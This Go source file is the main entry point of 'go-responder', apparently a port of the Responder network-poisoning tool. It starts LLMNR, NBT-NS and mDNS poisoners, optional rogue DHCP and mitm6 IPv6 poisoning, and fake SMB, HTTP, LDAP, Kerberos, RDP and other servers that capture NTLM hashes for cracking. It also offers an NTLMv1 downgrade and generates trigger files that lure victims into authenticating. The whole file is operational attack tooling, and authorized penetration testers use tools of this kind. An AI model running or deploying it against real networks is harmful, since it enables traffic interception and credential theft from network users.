package main

import (
	"encoding/hex"
	"flag"
	"fmt"
	"net"
	"os"
	"os/signal"
	"strings"
	"syscall"
	"time"

	"go-responder/internal/analyzer"
	"go-responder/internal/core"
	"go-responder/internal/db"
	"go-responder/internal/lnkgen"
	"go-responder/internal/poisoner"
	"go-responder/internal/server"
)

const banner = `
  ██████╗  ██████╗       ██████╗ ███████╗███████╗██████╗  ██████╗ ███╗   ██╗██████╗ ███████╗██████╗
 ██╔════╝ ██╔═══██╗      ██╔══██╗██╔════╝██╔════╝██╔══██╗██╔═══██╗████╗  ██║██╔══██╗██╔════╝██╔══██╗
 ██║  ███╗██║   ██║█████╗██████╔╝█████╗  ███████╗██████╔╝██║   ██║██╔██╗ ██║██║  ██║█████╗  ██████╔╝
 ██║   ██║██║   ██║╚════╝██╔══██╗██╔══╝  ╚════██║██╔═══╝ ██║   ██║██║╚██╗██║██║  ██║██╔══╝  ██╔══██╗
 ╚██████╔╝╚██████╔╝      ██║  ██║███████╗███████║██║     ╚██████╔╝██║ ╚████║██████╔╝███████╗██║  ██║
  ╚═════╝  ╚═════╝       ╚═╝  ╚═╝╚══════╝╚══════╝╚═╝      ╚═════╝ ╚═╝  ╚═══╝╚═════╝ ╚══════╝╚═╝  ╚═╝

  Network protocol Poisoner - Go static implementation
  Based on Responder by Laurent Gaffie (lgandx) - https://github.com/lgandx/Responder
  Go port for air-gapped environments (zero dependencies, single static binary)
  By @bl4ckarch 
  in-loving memory for Mum ❤️
`

func main() {
	iface := flag.String("i", "", "Network interface to listen on (required)")
	flag.BoolVar(&core.Verbose, "v", false, "Verbose output")
	flag.StringVar(&core.OutFile, "o", "hashes.txt", "Output file for captured hashes")
	challenge := flag.String("c", "", "Fixed NTLM challenge (hex). Random if not set.")
	analyze := flag.Bool("A", false, "Analyze mode: log queries but do not poison")

	dbPath := flag.String("db", "hashes.db", "Persistent credential database (JSON). Skips already-captured accounts.")

	noSMB := flag.Bool("no-smb", false, "Disable SMB server")
	noHTTP := flag.Bool("no-http", false, "Disable HTTP server")
	noHTTPS := flag.Bool("no-https", false, "Disable HTTPS server")
	noFTP := flag.Bool("no-ftp", false, "Disable FTP server")
	noSMTP := flag.Bool("no-smtp", false, "Disable SMTP server")
	noPOP3 := flag.Bool("no-pop3", false, "Disable POP3 server")
	noIMAP := flag.Bool("no-imap", false, "Disable IMAP server")
	noLDAP := flag.Bool("no-ldap", false, "Disable LDAP server")
	noLDAPS := flag.Bool("no-ldaps", false, "Disable LDAPS (LDAP over TLS, port 636) server")
	noDNS := flag.Bool("no-dns", false, "Disable DNS server")
	noDCERPC := flag.Bool("no-dcerpc", false, "Disable DCE-RPC server")
	noMSSQL := flag.Bool("no-mssql", false, "Disable MSSQL server")
	noWinRM := flag.Bool("no-winrm", false, "Disable WinRM server (port 5985)")
	noKerberos := flag.Bool("no-kerberos", false, "Disable Kerberos AS-REQ capture (port 88)")
	noProxy := flag.Bool("no-proxy", false, "Disable HTTP proxy NTLM capture (port 3128)")

	lm := flag.Bool("lm", false, "Force NTLMv1 by removing Extended Session Security flag (hashcat -m 5500)")

	selective := flag.Bool("selective", false, "Selective poisoning: only poison hosts where SMB signing is not required")

	wpad := flag.Bool("wpad", false, "Enable WPAD PAC file serving from HTTP server")
	wpadProxy := flag.String("wpad-proxy", "", "Proxy host:port to advertise in WPAD PAC file (default: self:3128)")

	mitm6 := flag.Bool("6", false, "Enable IPv6 DHCPv6/RA (mitm6-style) poisoning: advertise ourselves as IPv6 DNS server")
	noSNMP := flag.Bool("no-snmp", false, "Disable SNMP server")
	noMQTT := flag.Bool("no-mqtt", false, "Disable MQTT server")
	noRDP := flag.Bool("no-rdp", false, "Disable RDP server")
	noBrowser := flag.Bool("no-browser", false, "Disable NetBIOS Browser datagram sniffer (port 138)")
	dhcp := flag.Bool("dhcp", false, "Enable rogue DHCP poisoning (disruptive - answers DHCPDISCOVER/REQUEST with us as DNS/router)")
	dhcpPrimaryDNS := flag.String("dhcp-primary-dns", "", "Primary DNS to hand out via rogue DHCP (default: our IP)")
	dhcpSecondaryDNS := flag.String("dhcp-secondary-dns", "", "Secondary DNS to hand out via rogue DHCP")
	dhcpRouter := flag.String("dhcp-router", "", "Router/gateway to hand out via rogue DHCP (default: our IP)")
	kerberosForceNTLM := flag.Bool("kerberos-force-ntlm", false, "Kerberos: respond KDC_ERR_ETYPE_NOSUPP to force client NTLM fallback instead of capturing AS-REQ")
	smtpAuth := flag.String("smtp-auth", "", "Comma-separated SMTP AUTH mechanisms to advertise: ntlm,login,plain (default: all three; e.g. -smtp-auth login,plain drops NTLM to test downgrade)")
	configPath := flag.String("config", "", "Path to a Responder.conf-style config file (CLI flags override it)")

	lnkgenDir := flag.String("lnkgen", "", "Generate trigger files (SCF/URL/LNK/desktop.ini) in this directory and exit")

	respondTo := flag.String("RespondTo", "", "Comma-separated IPs to respond to (all others ignored)")
	flag.String("R", "", "Alias for --RespondTo")
	dontRespondTo := flag.String("DontRespondTo", "", "Comma-separated IPs to never respond to")
	flag.String("r", "", "Alias for --DontRespondTo")
	respondToName := flag.String("RespondToName", "", "Comma-separated hostnames to respond to")
	flag.String("T", "", "Alias for --RespondToName")
	dontRespondToName := flag.String("DontRespondToName", "", "Comma-separated hostnames to never respond to")
	flag.String("N", "", "Alias for --DontRespondToName")

	flag.Parse()

	if v := flag.Lookup("R").Value.String(); v != "" && *respondTo == "" {
		*respondTo = v
	}
	if v := flag.Lookup("r").Value.String(); v != "" && *dontRespondTo == "" {
		*dontRespondTo = v
	}
	if v := flag.Lookup("T").Value.String(); v != "" && *respondToName == "" {
		*respondToName = v
	}
	if v := flag.Lookup("N").Value.String(); v != "" && *dontRespondToName == "" {
		*dontRespondToName = v
	}

	// A typo in a filter IP used to produce an empty list, which silently
	// disabled filtering altogether (poison everyone).
	for _, spec := range []struct{ name, val string }{
		{"-RespondTo", *respondTo},
		{"-DontRespondTo", *dontRespondTo},
	} {
		for _, part := range strings.Split(spec.val, ",") {
			if part = strings.TrimSpace(part); part != "" && net.ParseIP(part) == nil {
				fmt.Fprintf(os.Stderr, "[-] invalid IP %q in %s\n", part, spec.name)
				os.Exit(1)
			}
		}
	}
	if core.OutFile == "" {
		fmt.Fprintln(os.Stderr, "[-] -o (hash output file) must not be empty")
		os.Exit(1)
	}

	resolveIface := func() (net.IP, error) {
		if *iface == "" {
			name, ip, err := core.GetDefaultIface()
			if err != nil {
				return nil, fmt.Errorf("no network interface found (use -i to specify one): %w", err)
			}
			fmt.Printf("[*] No interface specified, using %s (%s)\n", name, ip)
			*iface = name
			return ip, nil
		}
		return core.GetIfaceIP(*iface)
	}

	if *lnkgenDir != "" {
		ip, err := resolveIface()
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] %v\n", err)
			os.Exit(1)
		}
		if err := lnkgen.GenerateTriggerFiles(ip, *lnkgenDir); err != nil {
			fmt.Fprintf(os.Stderr, "[-] lnkgen: %v\n", err)
			os.Exit(1)
		}
		return
	}

	ip, err := resolveIface()
	if err != nil {
		fmt.Fprintf(os.Stderr, "[-] %v\n", err)
		flag.Usage()
		os.Exit(1)
	}

	core.IfaceName = *iface
	if *challenge != "" {
		b, err := hex.DecodeString(strings.ReplaceAll(*challenge, " ", ""))
		if err != nil || len(b) != 8 {
			fmt.Fprintf(os.Stderr, "[-] invalid -c challenge %q: expected 16 hex characters (8 bytes)\n", *challenge)
			os.Exit(1)
		}
	}
	core.InitSession(*challenge)

	// Config file first (if given), so CLI flags below always win.
	if *configPath != "" {
		conf, err := core.LoadResponderConf(*configPath)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] Cannot read config file %s: %v\n", *configPath, err)
			os.Exit(1)
		}
		conf.ApplyToGlobals()
	}

	core.AnalyzeMode = *analyze
	core.LMMode = *lm
	core.WPADEnabled = *wpad
	core.WPADProxyHost = *wpadProxy
	core.SelectiveMode = *selective
	if *kerberosForceNTLM {
		core.KerberosForceNTLM = true
	}
	core.ApplySMTPAuthList(*smtpAuth)

	core.RespondToIPs = append(core.RespondToIPs, core.ParseIPList(*respondTo)...)
	core.DontRespondIPs = append(core.DontRespondIPs, core.ParseIPList(*dontRespondTo)...)
	core.RespondToNames = append(core.RespondToNames, core.ParseNameList(*respondToName)...)
	core.DontRespondNames = append(core.DontRespondNames, core.ParseNameList(*dontRespondToName)...)
	if len(core.DontRespondToTLDs) == 0 {
		core.DontRespondToTLDs = []string{"_dosvc"} // Windows Delivery Optimization - matches upstream default
	}

	hashDB, err := db.Open(*dbPath)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[-] Cannot open credential DB %s: %v\n", *dbPath, err)
		os.Exit(1)
	}
	core.HashDB = hashDB

	// Pick a DCE-RPC port that is actually free before announcing it.
	if !*noDCERPC {
		core.SessionDCERPCPort = core.PickFreePort(ip, core.SessionDCERPCPort)
	}

	fmt.Print(banner)
	printStartup(ip, *dbPath, startupFlags{
		noSMB: *noSMB, noHTTP: *noHTTP, noHTTPS: *noHTTPS, noFTP: *noFTP, noSMTP: *noSMTP,
		noPOP3: *noPOP3, noIMAP: *noIMAP, noLDAP: *noLDAP, noLDAPS: *noLDAPS, noDNS: *noDNS, noDCERPC: *noDCERPC,
		noMSSQL: *noMSSQL, noWinRM: *noWinRM, noKerberos: *noKerberos, noProxy: *noProxy,
		noSNMP: *noSNMP, noMQTT: *noMQTT, noRDP: *noRDP, noBrowser: *noBrowser,
		mitm6: *mitm6, dhcp: *dhcp, selective: *selective,
	})

	go poisoner.PoisonLLMNR(ip)
	go poisoner.PoisonNBTNS(ip)
	go poisoner.PoisonMDNS(ip)
	if !*noDNS {
		go poisoner.ServeDNS(ip)
	}
	if *dhcp {
		opts := poisoner.DHCPOptions{ServerIP: ip}
		if *dhcpPrimaryDNS != "" {
			opts.PrimaryDNS = net.ParseIP(*dhcpPrimaryDNS)
		}
		if *dhcpSecondaryDNS != "" {
			opts.SecondaryDNS = net.ParseIP(*dhcpSecondaryDNS)
		}
		if *dhcpRouter != "" {
			opts.Router = net.ParseIP(*dhcpRouter)
		}
		go poisoner.ServeDHCP(ip, opts)
	}
	if *mitm6 {
		if iface6, err := net.InterfaceByName(*iface); err == nil {
			if ip6, err := core.GetIfaceLinkLocal(*iface); err == nil {
				go poisoner.RunMITM6(iface6, ip6)
			} else {
				core.LogError("-6/mitm6: no link-local IPv6 address on %s: %v", *iface, err)
			}
		} else {
			core.LogError("-6/mitm6: cannot resolve interface %s: %v", *iface, err)
		}
	}

	if !*noSMB {
		go server.ServeSMB(ip)
	}
	if !*noHTTP {
		go server.ServeHTTP(ip)
	}
	if !*noHTTPS {
		go server.ServeHTTPS(ip)
	}
	if !*noFTP {
		go server.ServeFTP(ip)
	}
	if !*noSMTP {
		go server.ServeSMTP(ip)
	}
	if !*noPOP3 {
		go server.ServePOP3(ip)
	}
	if !*noIMAP {
		go server.ServeIMAP(ip)
	}
	if !*noLDAP {
		go server.ServeLDAP(ip)
	}
	if !*noLDAPS {
		go server.ServeLDAPS(ip)
	}
	if !*noDCERPC {
		go server.ServeDCERPC(ip, core.SessionDCERPCPort)
	}
	if !*noMSSQL {
		go server.ServeMSSQL(ip)
	}
	if !*noWinRM {
		go server.ServeWinRM(ip)
	}
	if !*noKerberos {
		go server.ServeKerberos(ip)
	}
	if !*noProxy {
		go server.ServeProxy(ip)
	}
	if !*noSNMP {
		go server.ServeSNMP(ip)
	}
	if !*noMQTT {
		go server.ServeMQTT(ip)
	}
	if !*noRDP {
		go server.ServeRDP(ip)
	}
	if !*noBrowser {
		go server.ServeBrowser(ip)
	}

	fmt.Println("[+] Listening for events...")
	fmt.Println()

	// Periodically print the network map when analyze or selective mode is active.
	if core.AnalyzeMode || core.SelectiveMode {
		go func() {
			ticker := time.NewTicker(2 * time.Minute)
			defer ticker.Stop()
			for range ticker.C {
				analyzer.Global.PrintMap()
			}
		}()
	}

	sig := make(chan os.Signal, 1)
	signal.Notify(sig, syscall.SIGINT, syscall.SIGTERM)
	<-sig
	if core.AnalyzeMode || core.SelectiveMode {
		analyzer.Global.PrintMap()
	}
	printShutdown(hashDB)
}

type startupFlags struct {
	noSMB, noHTTP, noHTTPS, noFTP, noSMTP, noPOP3, noIMAP, noLDAP, noLDAPS, noDNS, noDCERPC bool
	noMSSQL, noWinRM, noKerberos, noProxy, noSNMP, noMQTT, noRDP, noBrowser                 bool
	mitm6, dhcp, selective                                                                  bool
}

func printStartup(ip net.IP, dbPath string, f startupFlags) {
	on := func(disabled bool) string {
		if disabled {
			return core.CRed + "OFF" + core.CReset
		}
		return core.CGreen + "ON " + core.CReset
	}

	fmt.Printf("[+] Poisoners:\n")
	fmt.Printf("    LLMNR                      [%s]\n", on(false))
	fmt.Printf("    NBT-NS                     [%s]\n", on(false))
	fmt.Printf("    MDNS                       [%s]\n", on(false))
	fmt.Printf("    DNS                        [%s]\n", on(f.noDNS))
	fmt.Printf("    DHCP (rogue, disruptive)   [%s]\n", on(!f.dhcp))
	fmt.Printf("    IPv6 DHCPv6/RA (mitm6)     [%s]\n", on(!f.mitm6))
	fmt.Println()

	fmt.Printf("[+] Servers:\n")
	fmt.Printf("    SMB server                 [%s]\n", on(f.noSMB))
	fmt.Printf("    HTTP server                [%s]\n", on(f.noHTTP))
	fmt.Printf("    HTTPS server               [%s]\n", on(f.noHTTPS))
	fmt.Printf("    FTP server                 [%s]\n", on(f.noFTP))
	fmt.Printf("    SMTP server                [%s]\n", on(f.noSMTP))
	fmt.Printf("    POP3 server                [%s]\n", on(f.noPOP3))
	fmt.Printf("    IMAP server                [%s]\n", on(f.noIMAP))
	fmt.Printf("    LDAP server                [%s]\n", on(f.noLDAP))
	fmt.Printf("    LDAPS server               [%s]\n", on(f.noLDAPS))
	fmt.Printf("    MSSQL server               [%s]\n", on(f.noMSSQL))
	fmt.Printf("    DCE-RPC server             [%s]\n", on(f.noDCERPC))
	fmt.Printf("    WinRM server               [%s]\n", on(f.noWinRM))
	fmt.Printf("    Kerberos server            [%s]\n", on(f.noKerberos))
	fmt.Printf("    HTTP Proxy                 [%s]\n", on(f.noProxy))
	fmt.Printf("    SNMP server                [%s]\n", on(f.noSNMP))
	fmt.Printf("    MQTT server                [%s]\n", on(f.noMQTT))
	fmt.Printf("    RDP server (CredSSP)       [%s]\n", on(f.noRDP))
	fmt.Printf("    Browser sniffer            [%s]\n", on(f.noBrowser))
	fmt.Println()

	fmt.Printf("[+] Generic Options:\n")
	fmt.Printf("    Responder NIC              [%s]\n", core.IfaceName)
	fmt.Printf("    Responder IP               [%s]\n", ip)
	fmt.Printf("    Challenge set              [%s]\n", core.ChallengeHexStr())
	fmt.Printf("    LM downgrade               [%v]\n", core.LMMode)
	fmt.Printf("    Analyze mode               [%v]\n", core.AnalyzeMode)
	fmt.Printf("    Selective poisoning        [%v]\n", f.selective)
	if core.WPADEnabled {
		fmt.Printf("    WPAD                       [ON - proxy %s]\n", core.WPADProxyHost)
	}
	fmt.Println()

	if len(core.RespondToIPs) > 0 {
		fmt.Printf("[+] RespondTo filter:         %v\n", core.RespondToIPs)
	}
	if len(core.DontRespondIPs) > 0 {
		fmt.Printf("[+] DontRespondTo filter:     %v\n", core.DontRespondIPs)
	}
	if len(core.RespondToNames) > 0 {
		fmt.Printf("[+] RespondToName filter:     %v\n", core.RespondToNames)
	}
	if len(core.DontRespondNames) > 0 {
		fmt.Printf("[+] DontRespondToName filter: %v\n", core.DontRespondNames)
	}

	fmt.Printf("[+] Current Session Variables:\n")
	fmt.Printf("    Responder Machine Name     [%s]\n", core.SessionMachineName)
	fmt.Printf("    Responder Domain Name      [%s]\n", core.SessionDomain)
	fmt.Printf("    Responder DCE-RPC Port     [%d]\n", core.SessionDCERPCPort)
	fmt.Printf("    Output file                [%s]\n", core.OutFile)
	knownCount := 0
	if core.HashDB != nil {
		knownCount = core.HashDB.UniqueUsers()
	}
	fmt.Printf("    Credential DB              [%s]", dbPath)
	if knownCount > 0 {
		fmt.Printf("  %s%d account(s) already known%s", core.CYellow, knownCount, core.CReset)
	} else {
		fmt.Printf("  %s(empty)%s", core.CDim, core.CReset)
	}
	fmt.Println()
	fmt.Println()
}

func printShutdown(hashDB *db.DB) {
	sep := strings.Repeat("─", 60)
	fmt.Printf("\n%s%s%s\n", core.CDim, sep, core.CReset)
	fmt.Printf("%s[*]%s Session complete\n", core.CCyan, core.CReset)
	if hashDB != nil {
		total := hashDB.Count()
		unique := hashDB.UniqueUsers()
		fmt.Printf("    %sCaptures (total) :%s %d\n", core.CDim, core.CReset, total)
		fmt.Printf("    %sUnique accounts  :%s %d\n", core.CDim, core.CReset, unique)
	}
	fmt.Printf("    %sHashes (hashcat) :%s %s\n", core.CDim, core.CReset, core.OutFile)
	fmt.Printf("%s%s%s\n\n", core.CDim, sep, core.CReset)
}
